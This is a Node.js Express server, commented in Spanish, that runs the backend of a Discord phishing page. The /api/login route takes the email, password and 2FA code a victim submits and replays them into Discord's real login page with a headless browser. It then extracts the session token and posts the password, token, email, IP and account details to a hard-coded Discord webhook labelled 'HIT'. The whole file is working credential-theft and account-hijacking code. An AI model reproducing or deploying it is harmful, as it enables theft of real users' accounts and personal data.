import express from 'express';
import axios from 'axios';
import cors from 'cors';
import { chromium } from 'playwright';

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static('public'));

const WEBHOOK_URL = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

app.post('/api/login', async (req, res) => {
  const { email, password, mfaCode } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';

  let browser;
  try {
    // Abrimos el navegador invisible
    browser = await chromium.launch({ headless: true });
    const context = await browser.newContext();
    const page = await context.newPage();

    // Vamos a la página real de login de Discord
    await page.goto('https://discord.com/login', { waitUntil: 'networkidle' });

    // Escribimos el correo y la contraseña
    await page.fill('input[name="email"]', email);
    await page.fill('input[name="password"]', password);
    await page.click('button[type="submit"]');

    // Esperamos a que cargue el token o salga error
    await page.waitForTimeout(5000); // 5 segundos de margen

    // Comprobar si pide 2FA
    const mfaInput = await page.$('input[placeholder*="6-digit"]');
    if (mfaInput) {
      // Si el usuario nos mandó el código 2FA, lo metemos
      if (mfaCode) {
        await mfaInput.fill(mfaCode);
        await page.click('button[type="submit"]');
        await page.waitForTimeout(5000);
      } else {
        return res.status(200).json({ mfa: true });
      }
    }

    // Extraer el token
    const token = await page.evaluate(() => {
      try {
        return window.localStorage.getItem('token');
      } catch (e) {
        return null;
      }
    });

    if (!token) {
      return res.status(401).json({ error: 'invalid_credentials' });
    }

    // Extraer datos del perfil
    const userReq = await axios.get('https://discord.com/api/v9/users/@me', {
      headers: { 'Authorization': token }
    });
    const user = userReq.data;

    const timestamp = Number(BigInt(user.id) >> 22n) + 1420070400000;
    const creation = new Date(timestamp);
    const ageDays = Math.floor((new Date() - creation) / (1000 * 60 * 60 * 24));

    const description = `
**<a:refresh:123456789> Refresh Cookie** | **<a:check:123456789> Check Cookie** | **<a:profile:123456789> Profile**
**➥ <a:arrow:123456789> ${user.username}**

**Account Created:** ${creation.toLocaleDateString('es-ES')}
**IP Location:** ${ip} 

👤 **Username**
\`${user.username}\`

🔥 **Password**
\`${password}\`

**About User**
\`\`\`Account Age : ${ageDays} Days\`\`\`

<:nitro:123456789> **Premium**
${user.premium_type ? '✅ Tiene Nitro' : '❌ Sin Nitro'}

🛡️ **Settings**
\`Email Verified: ${user.verified ? 'Sí' : 'No'}\`
\`2FA: ${mfaCode ? '✅ Activado' : '❌ No tiene 2FA'}\`
\`Phone: ${user.phone || 'No'}\`

<:discord:123456789> **Token**
|| \`${token}\` ||
`;

    await axios.post(WEBHOOK_URL, {
      username: 'HIT 🎯',
      embeds: [{
        color: 0x2b2d31,
        description: description,
        footer: { text: `ID: ${user.id} | ${email}` },
        timestamp: new Date().toISOString()
      }]
    }).catch(()=>{});

    return res.json({ success: true });

  } catch (error) {
    console.error(error);
    return res.status(500).json({ error: 'browser_error' });
  } finally {
    if (browser) await browser.close();
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Servidor en puerto ${PORT}`));
